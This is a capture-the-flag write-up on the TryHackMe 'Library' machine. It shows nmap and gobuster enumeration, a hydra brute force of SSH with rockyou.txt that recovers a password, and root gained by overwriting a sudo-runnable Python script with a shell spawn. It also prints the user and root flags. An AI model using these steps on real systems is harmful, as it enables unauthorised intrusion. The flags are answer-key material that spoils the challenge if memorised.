# THM-Library CTF Tryhackme
# THM-Library **CTF**

***Author: Nikita Panwar***

### Scenario

boot2root machine for FIT and bsides guatemala CTF

## Reconnaissance

### Nmap Scan

```bash
nmap -sV 10.48.131.241       
Starting Nmap 7.95 ( https://nmap.org ) at 2026-01-08 02:47 EST
Nmap scan report for 10.48.131.241
Host is up (0.092s latency).
Not shown: 998 closed tcp ports (reset)
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 7.2p2 Ubuntu 4ubuntu2.8 (Ubuntu Linux; protocol 2.0)
80/tcp open  http    Apache httpd 2.4.18 ((Ubuntu))
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 9.56 seconds
```

**Result:**

```bash
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 7.2p2 Ubuntu 4ubuntu2.8
80/tcp open  http    Apache httpd 2.4.18 ((Ubuntu))
```

**Findings:**

- SSH service available → possible credential attack
- Web server running Apache
- OS appears to be Ubuntu 16.04

## Web Enumeration

### Directory Brute force (Gobuster)

```bash
gobusterdir -u http://10.48.131.241/ -w /usr/share/wordlists/dirb/common.txt
```

**Interesting Results:**

```bash
===============================================================
Gobuster v3.6
by OJ Reeves (@TheColonial) & Christian Mehlmauer (@firefart)
===============================================================
[+] Url:                     http://10.48.131.241/
[+] Method:                  GET
[+] Threads:                 10
[+] Wordlist:                /usr/share/wordlists/dirb/common.txt
[+] Negative Status codes:   404
[+] User Agent:              gobuster/3.6
[+] Timeout:                 10s
===============================================================
Starting gobuster in directory enumeration mode
===============================================================
/.hta                 (Status: 403) [Size: 292]
/.htaccess            (Status: 403) [Size: 297]
/.htpasswd            (Status: 403) [Size: 297]
/images               (Status: 301) [Size: 315] [--> http://10.48.131.241/images/]
/index.html           (Status: 200) [Size: 5439]
/robots.txt           (Status: 200) [Size: 33]
/server-status        (Status: 403) [Size: 301]
Progress: 4614 / 4615 (99.98%)
===============================================================
Finished
===============================================================
```

**Analysis:**

- `.htpasswd` strongly indicates authentication
- `robots.txt` accessible → likely contains a hint
- No admin panel or dynamic pages discovered

---

## robots.txt

```bash
User-agent: rockyou
Disallow: /
```

**CTF Meaning:**

- `rockyou` → explicit hint to use **rockyou.txt**
- Suggests password brute-forcing is required
- Authentication is protecting content

## Source Code Review

### Username Disclosure

From `index.html` page source:

```bash
Postedon June29th2009by meliodas
```

Additional usernames in comments:

- `root`
- `www-data`

**Conclusion:**

- `meliodas` is a valid system user
- Likely the SSH login target

## Initial Access (SSH)

Since:

- SSH is open
- Username is known
- Password wordlist is hinted

An SSH brute-force attack was performed.

### Hydra Attack

```bash
hydra -l  meliodas -P /usr/share/wordlists/rockyou.txt 10.48.131.241 ssh
Hydra v9.5 (c) 2023 by van Hauser/THC & David Maciejak - Please do not use in military or secret service organizations, or for illegal purposes (this is non-binding, these *** ignore laws and ethics anyway).

Hydra (https://github.com/vanhauser-thc/thc-hydra) starting at 2026-01-08 02:58:39
[WARNING] Many SSH configurations limit the number of parallel tasks, it is recommended to reduce the tasks: use -t 4
[DATA] max 16 tasks per 1 server, overall 16 tasks, 14344399 login tries (l:1/p:14344399), ~896525 tries per task
[DATA] attacking ssh://10.48.131.241:22/
[22][ssh] host: 10.48.131.241   login: meliodas   password: iloveyou1
1 of 1 target successfully completed, 1 valid password found
[WARNING] Writing restore file because 3 final worker threads did not complete until end.
[ERROR] 3 targets did not resolve or could not be connected
[ERROR] 0 target did not complete
Hydra (https://github.com/vanhauser-thc/thc-hydra) finished at 2026-01-08 02:59:33
```

**Credentials Found:**

```bash
Username: meliodas
Password: iloveyou1
```

## User Access

### SSH Login

```bash
ssh meliodas@10.48.131.241        
The authenticity of host '10.48.131.241 (10.48.131.241)' can't be established.
ED25519 key fingerprint is SHA256:Ykgtf0Q1wQcyrBaGkW4BEBf3eK/QPGXnmEMgpaLxmzs.
This key is not known by any other names.
Are you sure you want to continue connecting (yes/no/[fingerprint])? yes
Warning: Permanently added '10.48.131.241' (ED25519) to the list of known hosts.
meliodas@10.48.131.241's password:iloveyou1 --> Paste it here 
Welcome to Ubuntu 16.04.6 LTS (GNU/Linux 4.4.0-159-generic x86_64)

 * Documentation:  https://help.ubuntu.com
 * Management:     https://landscape.canonical.com
 * Support:        https://ubuntu.com/advantage
Last login: Sat Aug 24 14:51:01 2019 from 192.168.15.118
meliodas@ubuntu:~$ ls
bak.py  user.txt
meliodas@ubuntu:~$ cat user.txt
6d488cbb3f111d135722c33cb635f4ec

```

Listing home directory:

```
meliodas@ubuntu:~$ ls
bak.py  user.txt
```

```
bak.py
user.txt
```

---

## User Flag

```
meliodas@ubuntu:~$ cat user.txt
6d488cbb3f111d135722c33cb635f4ec
```

## Privilege Escalation Enumeration

### Sudo Permissions

```
meliodas@ubuntu:~$ sudo -l
```

**Output:**

```
Matching Defaults entries for meliodas on ubuntu:
    env_reset, mail_badpass,
    secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin

User meliodas may run the following commands on ubuntu:
    (ALL) NOPASSWD: /usr/bin/python* /home/meliodas/bak.py
```

**Key Insight:**

- User can run Python as root
- The script is user-writable
- No password required → critical misconfiguration

---

## Privilege Escalation (Root)

### 📜 Overwriting `bak.py`

```
meliodas@ubuntu:~$ nano bak.py 
meliodas@ubuntu:~$ rm bak.py 
rm: remove write-protected regular file 'bak.py'? y
meliodas@ubuntu:~$ touch bak.py
meliodas@ubuntu:~$ echo 'import pty;pty.spawn("/bin/bash")' > bak.py
```

### 🔥 Execute Script as Root

```
meliodas@ubuntu:~$  sudo python /home/meliodas/bak.py
```

**Result:**

```
root@ubuntu:~# whoami
root
```

## 👑 Root Flag

```
root@ubuntu:~# ls 
bak.py  user.txt
root@ubuntu:~# cd /root
root@ubuntu:/root# ls
root.txt
root@ubuntu:/root# cat root.txt
e8c8c6c256c35515d1d344ee0488c617
```

**Root Flag:**

```
e8c8c6c256c35515d1d344ee0488c617
```
